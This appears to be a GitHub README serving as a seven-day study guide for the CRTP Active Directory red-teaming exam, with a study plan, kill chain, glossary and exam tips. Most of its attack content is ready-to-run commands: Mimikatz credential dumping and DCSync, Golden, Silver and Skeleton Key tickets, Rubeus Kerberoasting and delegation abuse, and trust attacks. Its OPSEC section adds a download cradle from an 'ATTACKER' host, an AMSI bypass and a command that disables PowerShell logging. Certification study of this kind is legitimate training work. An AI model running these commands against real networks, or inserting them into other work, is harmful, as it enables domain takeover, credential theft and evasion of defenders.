# CRTP-in-7Days
A comprehensive 7-day CRTP exam preparation guide covering Active Directory red teaming from foundational enumeration to full domain compromise. Includes a structured study plan, complete kill chain methodology, key concepts glossary, and real-world command references for tools like Mimikatz, Rubeus, and PowerView.

# 🔴 CRTP Red Teaming Methodology

> **Goal:** Full Active Directory compromise — from foothold to Domain Admin to Enterprise Admin — within 7 days of focused study and lab practice.

---

## 📋 Table of Contents

1. [7-Day Study Plan](#7-day-study-plan)
2. [Attack Methodology (Kill Chain)](#attack-methodology-kill-chain)
3. [Key Concepts & Glossary](#key-concepts--glossary)
4. [Command Reference](#command-reference)
5. [Exam Tips](#exam-tips)

---

## 7-Day Study Plan

### Day 1 — Foundations

**Focus:** Active Directory architecture, PowerShell for red teamers, lab setup

- [ ] Active Directory architecture overview (domain, forest, trusts)
- [ ] Understand AD objects: users, groups, computers, GPOs, OUs
- [ ] PowerShell execution policy bypass techniques
- [ ] AMSI bypass (understand why, not just how)
- [ ] Lab setup: import PowerView, BloodHound, Invoke-Mimikatz

**Tools to set up:** `PowerView` · `BloodHound + SharpHound` · `Invoke-Mimikatz` · `ADModule`

> 💡 Get comfortable running PowerShell in a constrained environment. OPSEC-safe execution is non-negotiable from day one.

---

### Day 2 — Enumeration

**Focus:** Map the domain completely before touching anything

- [ ] Domain enumeration: users, groups, computers, DCs
- [ ] ACL / ACE enumeration with PowerView
- [ ] GPO and OU enumeration
- [ ] SPN enumeration (identify Kerberoastable accounts)
- [ ] BloodHound collection and graph analysis
- [ ] Find shortest paths to Domain Admins in BloodHound

**Tools:** `PowerView` · `BloodHound` · `SharpHound` · `ADModule` · `Get-NetSession`

> ⚠️ **Enumeration is your most important skill.** Beginners rush to exploit. Experts enumerate. Missing one ACE or delegation attribute is how you fail to reach DA in the exam.

---

### Day 3 — Local Privilege Escalation

**Focus:** Escalate from low-priv shell to local admin

- [ ] Weak service permissions and unquoted service paths
- [ ] AlwaysInstallElevated and registry privesc
- [ ] Token impersonation (Potato attacks)
- [ ] PowerUp full enumeration
- [ ] Bypassing AV/Defender for privesc tools

**Tools:** `PowerUp` · `BeRoot` · `Invoke-TokenManipulation` · `PrintSpoofer`

> 💡 You often start the exam with a low-privilege shell. Know how to escalate before attempting lateral movement.

---

### Day 4 — Lateral Movement & Credential Access

**Focus:** Harvest credentials and move across machines

- [ ] LSASS dumping with Mimikatz (`sekurlsa::logonpasswords`)
- [ ] SAM database extraction
- [ ] Kerberoasting — request, dump, crack offline
- [ ] AS-REP Roasting — no pre-auth accounts
- [ ] Pass-the-Hash (PTH) with NTLM hashes
- [ ] Overpass-the-Hash — convert NTLM hash to full TGT
- [ ] Pass-the-Ticket (PTT) with Rubeus

**Tools:** `Mimikatz` · `Rubeus` · `Invoke-Mimikatz` · `Impacket` · `Hashcat` / `John`

> ⚠️ Kerberoasting and AS-REP Roasting are almost always tested in CRTP. Practice cracking with Hashcat wordlists.

---

### Day 5 — Domain Privilege Escalation

**Focus:** Escalate to Domain Admin via delegation and ACL abuse

- [ ] Unconstrained delegation — identify targets, exploit with printer bug + Rubeus monitor
- [ ] Constrained delegation — S4U2Self + S4U2Proxy abuse
- [ ] Resource-Based Constrained Delegation (RBCD)
- [ ] ACL abuse: `GenericAll`, `WriteDACL`, `ForceChangePassword`, `GenericWrite`
- [ ] GPO abuse for command execution as DA
- [ ] AdminSDHolder persistence via ACL

**Tools:** `PowerView` · `Rubeus` · `Invoke-ACLPwn` · `StandIn`

> ⚠️ **Day 5 is the hardest.** Unconstrained delegation + printer bug = fastest DA path. Understand each delegation type — they are all different attacks.

---

### Day 6 — Domain Persistence & Forest Attacks

**Focus:** Maintain access, escalate to Enterprise Admin

- [ ] Extract krbtgt hash via DCSync or lsadump::lsa
- [ ] Golden Ticket — forge TGT, 10-year validity
- [ ] Silver Ticket — forge TGS for specific service
- [ ] Skeleton Key — patch LSASS for master password
- [ ] DSRM abuse — local admin on all DCs
- [ ] Cross-domain trust attacks
- [ ] SID history injection for cross-domain escalation
- [ ] Cross-forest trust attacks

**Tools:** `Mimikatz` · `Impacket` · `PowerView` · `Rubeus`

> 💡 Golden Ticket = krbtgt hash. Silver Ticket = service account hash. Know the difference — they appear on every CRTP exam.

---

### Day 7 — Full Lab Run & Exam Prep

**Focus:** Simulate the exam, fix weak areas

- [ ] Run full domain compromise from scratch — no notes allowed for first 2 hours
- [ ] Document methodology and build personal command cheat sheet
- [ ] Revisit weak areas from Days 1–6
- [ ] Time yourself — CRTP exam is 24 hours
- [ ] Verify BloodHound shortest-path query workflow
- [ ] Prepare screenshot workflow for report

**Tools:** All tools · BloodHound · Custom scripts · Notes

> ✅ The exam requires a written report. Screenshot every command and its output as you go. Do not rely on terminal scrollback.

---

## Attack Methodology (Kill Chain)

Follow this order on every engagement. Enumeration is never "done" — revisit after every privilege gain.

---

### Phase 1 — Reconnaissance & Enumeration

Map the domain fully before touching anything. Identify users, groups, ACLs, trusts, SPNs, and delegation settings.

```powershell
# Domain basics
Get-NetDomain
Get-NetDomainController

# Users and groups
Get-NetUser | select samaccountname, description, memberof
Get-NetGroup -GroupName "Domain Admins" -Recurse
Get-NetGroupMember -GroupName "Domain Admins"

# Computers
Get-NetComputer -FullData | select name, operatingsystem

# SPNs (Kerberoastable accounts)
Get-NetUser -SPN | select samaccountname, serviceprincipalname

# ACL enumeration
Find-InterestingDomainAcl -ResolveGUIDs

# BloodHound collection
Invoke-BloodHound -CollectionMethod All -Verbose
```

---

### Phase 2 — Initial Foothold / Local Privilege Escalation

Escalate to local admin on at least one machine. Token impersonation, service misconfigs, or ACL abuse.

```powershell
# PowerUp full check
Invoke-AllChecks

# Unquoted service paths
Get-ServiceUnquoted

# Weak service permissions
Get-ModifiableServiceFile

# Token impersonation
Invoke-TokenManipulation -ImpersonateUser -Username "domain\admin"
```

---

### Phase 3 — Credential Harvesting

Dump credentials from LSASS, SAM, or via Kerberos attacks. Prefer hashes and tickets over plaintext.

```powershell
# LSASS dump
Invoke-Mimikatz -Command '"sekurlsa::logonpasswords"'

# SAM dump
Invoke-Mimikatz -Command '"lsadump::sam"'

# Kerberoasting
Rubeus.exe kerberoast /outfile:hashes.txt
# Then crack: hashcat -a 0 -m 13100 hashes.txt wordlist.txt

# AS-REP Roasting (no pre-auth accounts)
Rubeus.exe asreproast /outfile:asrep.txt
# Then crack: hashcat -a 0 -m 18200 asrep.txt wordlist.txt
```

---

### Phase 4 — Lateral Movement

Move across machines using harvested credentials. Overpass-the-Hash gives a full Kerberos TGT — better OPSEC than PTH.

```powershell
# Pass-the-Hash (NTLM)
Invoke-Mimikatz -Command '"sekurlsa::pth /user:admin /domain:corp.local /ntlm:HASH /run:powershell.exe"'

# Overpass-the-Hash (NTLM → Kerberos TGT)
Rubeus.exe asktgt /user:admin /domain:corp.local /rc4:HASH /ptt

# Verify ticket
klist

# Remote execution
Enter-PSSession -ComputerName TARGET
Invoke-Command -ComputerName TARGET -ScriptBlock { whoami }
```

---

### Phase 5 — Domain Privilege Escalation

Escalate to Domain Admin. Primary paths: delegation abuse, ACL abuse, or Kerberoasting a DA-equivalent account.

```powershell
# Find unconstrained delegation computers
Get-NetComputer -Unconstrained | select name

# Monitor for incoming TGTs (needs local admin on unconstrained host)
Rubeus.exe monitor /interval:5 /targetuser:DC$

# Trigger printer bug (SpoolSample / MS-RPRN)
SpoolSample.exe TARGET-DC UNCONSTRAINED-HOST

# Pass extracted TGT
Rubeus.exe ptt /ticket:BASE64_TICKET

# ACL abuse — add self to group
Add-DomainGroupMember -Identity "Domain Admins" -Members "attacker"

# RBCD attack
Set-DomainObject -Identity TARGET -Set @{'msds-allowedtoactonbehalfofotheridentity'='...'}
Rubeus.exe s4u /user:ATTACKER$ /rc4:HASH /impersonateuser:administrator /msdsspn:cifs/TARGET /ptt
```

---

### Phase 6 — Domain Persistence

Maintain access across reboots and password resets. Golden Ticket persists even after DA password change.

```powershell
# Extract krbtgt hash (requires DA)
Invoke-Mimikatz -Command '"lsadump::lsa /patch"'
# OR via DCSync (requires DS-Replication-Get-Changes-All)
Invoke-Mimikatz -Command '"lsadump::dcsync /user:krbtgt"'

# Golden Ticket
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-... /krbtgt:HASH /id:500 /ptt"'

# Silver Ticket (for specific service)
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-... /target:srv01.corp.local /service:cifs /rc4:SERVICE_HASH /ptt"'

# Skeleton Key (does not survive reboot)
Invoke-Mimikatz -Command '"misc::skeleton"'
# All accounts now accept password: mimikatz
```

---

### Phase 7 — Cross-Domain / Forest Attacks

Move from child to parent domain or across forest trusts using SID history or trust keys.

```powershell
# Enumerate trusts
Get-NetForestTrust
Get-NetDomainTrust

# Extract inter-domain trust key
Invoke-Mimikatz -Command '"lsadump::trust /patch"'

# Golden Ticket with SID history (child → parent domain)
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:child.corp.local /sid:CHILD_SID /krbtgt:CHILD_KRBTGT /sids:PARENT_ENTERPRISE_ADMIN_SID /ptt"'

# Cross-forest TGT with trust key
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:corp.local /sid:CORP_SID /rc4:TRUST_KEY /service:krbtgt /target:partner.local /ptt"'
```

---

## Key Concepts & Glossary

| Term | Definition |
|---|---|
| **Golden Ticket** | Forged TGT using the krbtgt hash. Valid for 10 years by default. Persists after domain admin password reset. |
| **Silver Ticket** | Forged TGS using a specific service account hash. No DC contact needed. Stealthier than Golden. |
| **Kerberoasting** | Request TGS tickets for SPN accounts and crack them offline. Target service accounts with weak passwords. |
| **AS-REP Roasting** | Attack accounts with pre-authentication disabled. No credentials needed to request the hash. |
| **Unconstrained Delegation** | Machine/service receives full TGT of any authenticating user. High-value target — combine with Printer Bug. |
| **Constrained Delegation** | Machine can impersonate users to specific services. Exploitable via S4U2Self + S4U2Proxy chain. |
| **RBCD** | Resource-Based Constrained Delegation. Configured on the resource, not the caller. Attacker-controlled if write access exists. |
| **DCSync** | Mimic DC replication to pull all hashes. Requires `DS-Replication-Get-Changes-All` privilege. |
| **Pass-the-Hash (PTH)** | Authenticate using NTLM hash without cracking. Works over SMB, WMI, PSExec. |
| **Overpass-the-Hash** | Convert NTLM hash to a full Kerberos TGT. Better OPSEC than PTH — uses Kerberos instead of NTLM. |
| **Pass-the-Ticket (PTT)** | Inject a Kerberos ticket directly into the current session. Use with Rubeus `/ptt` flag. |
| **AMSI Bypass** | Defeat Anti-Malware Scan Interface to run offensive PowerShell tools. Required before loading most tools. |
| **BloodHound** | Graph-based AD attack path analyser. Run SharpHound to collect, visualise in Neo4j. |
| **ACL / ACE Abuse** | Exploit misconfigured access control entries. Key rights: `GenericAll`, `WriteDACL`, `ForceChangePassword`, `GenericWrite`. |
| **AdminSDHolder** | AD template that resets ACLs on protected groups every 60 minutes. Abuse by adding yourself to its ACL for persistence. |
| **SID History** | Attribute storing previous SIDs from domain migrations. Can be injected via Mimikatz to escalate across domain trusts. |
| **Skeleton Key** | Patches LSASS on a DC to accept a universal master password. Does not survive a reboot. |
| **Printer Bug (MS-RPRN)** | Forces a machine to authenticate back to an attacker-controlled host. Used to capture TGTs from DCs. |
| **krbtgt** | The Kerberos service account. Its hash signs all TGTs in the domain — the most sensitive secret in AD. |

---

## Command Reference

### PowerView Essentials

```powershell
# Domain info
Get-NetDomain
Get-NetDomainController
Get-NetForest
Get-NetForestDomain
Get-NetForestTrust
Get-NetDomainTrust

# Users / Groups
Get-NetUser
Get-NetUser -SPN                          # Kerberoastable
Get-NetUser -PreauthNotRequired           # AS-REP Roastable
Get-NetGroup -GroupName "Domain Admins" -Recurse
Get-NetGroupMember -GroupName "Enterprise Admins"

# Computers
Get-NetComputer -Unconstrained            # Unconstrained delegation
Get-NetComputer -TrustedToAuth            # Constrained delegation

# ACL
Find-InterestingDomainAcl -ResolveGUIDs
Get-DomainObjectAcl -Identity "Domain Admins" -ResolveGUIDs

# GPO
Get-NetGPO
Get-NetGPOGroup                           # GPOs with local group membership
```

### Rubeus Essentials

```powershell
# Kerberoasting
Rubeus.exe kerberoast /outfile:hashes.txt

# AS-REP Roasting
Rubeus.exe asreproast /outfile:asrep.txt

# Request TGT (Overpass-the-Hash)
Rubeus.exe asktgt /user:admin /domain:corp.local /rc4:HASH /ptt

# Monitor for incoming TGTs (on unconstrained delegation host)
Rubeus.exe monitor /interval:5 /targetuser:DC$

# S4U (RBCD / constrained delegation)
Rubeus.exe s4u /user:MACHINE$ /rc4:HASH /impersonateuser:administrator /msdsspn:cifs/TARGET /ptt

# List current tickets
Rubeus.exe triage

# Dump tickets from memory
Rubeus.exe dump /luid:0x3e4
```

### Mimikatz Essentials

```powershell
# LSASS credentials
Invoke-Mimikatz -Command '"sekurlsa::logonpasswords"'

# Kerberos tickets from memory
Invoke-Mimikatz -Command '"sekurlsa::tickets /export"'

# SAM hashes
Invoke-Mimikatz -Command '"lsadump::sam"'

# DCSync — pull specific user hash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:krbtgt"'
Invoke-Mimikatz -Command '"lsadump::dcsync /user:Administrator"'

# All hashes via patch
Invoke-Mimikatz -Command '"lsadump::lsa /patch"'

# Golden Ticket
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:corp.local /sid:SID /krbtgt:HASH /id:500 /ptt"'

# Silver Ticket
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:corp.local /sid:SID /target:server /service:cifs /rc4:HASH /ptt"'

# Skeleton Key
Invoke-Mimikatz -Command '"misc::skeleton"'

# Trust key extraction
Invoke-Mimikatz -Command '"lsadump::trust /patch"'

# Overpass-the-Hash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:admin /domain:corp.local /ntlm:HASH /run:powershell.exe"'
```

### OPSEC — PowerShell Setup

```powershell
# Bypass execution policy (no admin needed)
powershell -ExecutionPolicy Bypass -File script.ps1

# In-memory download cradle (no disk drop)
iex (New-Object Net.WebClient).DownloadString('http://ATTACKER/PowerView.ps1')

# AMSI bypass (run before loading any offensive tool)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# Disable logging
Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -Value 0
```

---

## Exam Tips

### Before the Exam

> ✅ **Build a personal command cheat sheet.** The CRTP exam is open-notes. Prepare a one-page reference for PowerView, Rubeus, and Mimikatz. Speed is everything in 24 hours.

> ✅ **Complete every lab task at least twice.** No amount of reading substitutes for 50+ hours of hands-on lab time.

> ✅ **Understand Kerberos protocol flow.** AS-REQ → TGT → TGS-REQ → TGS → Service. Every attack (Kerberoast, S4U, Golden/Silver) maps directly to a step in this flow.

---

### During the Exam

> ⚠️ **Run BloodHound first.** The "Shortest Paths to Domain Admins" query often reveals the entire attack chain within the first 30 minutes.

> ⚠️ **Enumerate before you exploit.** Missing one ACE or one delegation attribute is how candidates fail to reach DA.

> ⚠️ **AMSI bypass before loading any tool.** Set up your PowerShell session before importing PowerView, Rubeus, or Mimikatz.

> ⚠️ **Screenshot every command and output as you go.** CRTP requires a written report. Do not rely on terminal scrollback — you will lose evidence.

---

### Decision Tree (When Stuck)

```
No DA yet?
├── Try Kerberoasting a privileged service account
├── Check delegation (Get-NetComputer -Unconstrained / -TrustedToAuth)
├── Check ACL abuse (Find-InterestingDomainAcl)
├── Check GPO abuse (Get-NetGPOGroup)
└── Re-run BloodHound with different collection method

Have local admin but no DA path?
├── Dump LSASS — look for cached DA credentials
├── Check unconstrained delegation on this machine
└── Lateral move to other machines and repeat

Reached DA but not EA?
├── Enumerate cross-domain/forest trusts
├── Extract trust key or child krbtgt
└── Golden Ticket with SID history (/sids: Enterprise Admins SID)
```

---

### Quick Reference: Hash Types for Hashcat

| Attack | Mode | Example |
|---|---|---|
| Kerberoasting (RC4) | `-m 13100` | `hashcat -a 0 -m 13100 hashes.txt rockyou.txt` |
| AS-REP Roasting | `-m 18200` | `hashcat -a 0 -m 18200 asrep.txt rockyou.txt` |
| NTLM hash | `-m 1000` | `hashcat -a 0 -m 1000 ntlm.txt rockyou.txt` |
| NetNTLMv2 | `-m 5600` | `hashcat -a 0 -m 5600 netntlm.txt rockyou.txt` |

---

**
